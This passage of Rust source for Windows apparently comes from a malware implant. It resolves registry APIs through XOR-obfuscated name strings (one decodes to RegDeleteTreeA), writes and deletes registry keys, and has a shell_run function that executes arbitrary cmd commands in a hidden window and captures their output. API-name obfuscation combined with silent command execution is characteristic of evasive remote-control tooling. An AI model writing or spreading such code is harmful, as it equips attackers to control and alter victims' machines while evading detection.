    let r = unsafe { fo(root, sub.as_ptr() as *const u8, 0, KEY_WRITE, &mut hkey) };
    if r != 0 {
        reg_close_root(root, root_owned);
        return Err(format!("RegOpenKeyEx: {r}"));
    }
    unsafe { fd(hkey, vn.as_ptr() as *const u8) };
    unsafe { fx(hkey) };
    reg_close_root(root, root_owned);
    Ok(())
}

#[cfg(target_os = "windows")]
fn reg_delete_key_tree(hive: &str, subkey: &str) {
    type RegDeleteTreeAFn = unsafe extern "system" fn(isize, *const u8) -> i32;
    let adv = adv_base();
    if adv == 0 { return; }
    let p = unsafe { adv_fn(adv, &[0x08,0x3F,0x3D,0x1E,0x3F,0x36,0x3F,0x2E,0x3F,0x0E,0x28,0x3F,0x3F,0x1B,0x5A]) };
    if let Some(p) = p {
        let f: RegDeleteTreeAFn = unsafe { core::mem::transmute(p) };
        let s = match std::ffi::CString::new(subkey) { Ok(s) => s, Err(_) => return };
        let (root, root_owned) = reg_root(hive);
        unsafe { f(root, s.as_ptr() as *const u8) };
        reg_close_root(root, root_owned);
    }
}

fn shell_run(cmd: &str) -> Result<Vec<u8>, String> {
    use std::os::windows::process::CommandExt;
    const CREATE_NO_WINDOW: u32 = 0x08000000;
    match std::process::Command::new("cmd")
        .args(["/C", cmd])
        .creation_flags(CREATE_NO_WINDOW)
        .output()
    {
        Ok(o)  => { let mut d = o.stdout; d.extend_from_slice(&o.stderr); Ok(d) }
        Err(e) => Err(e.to_string()),
    }
}
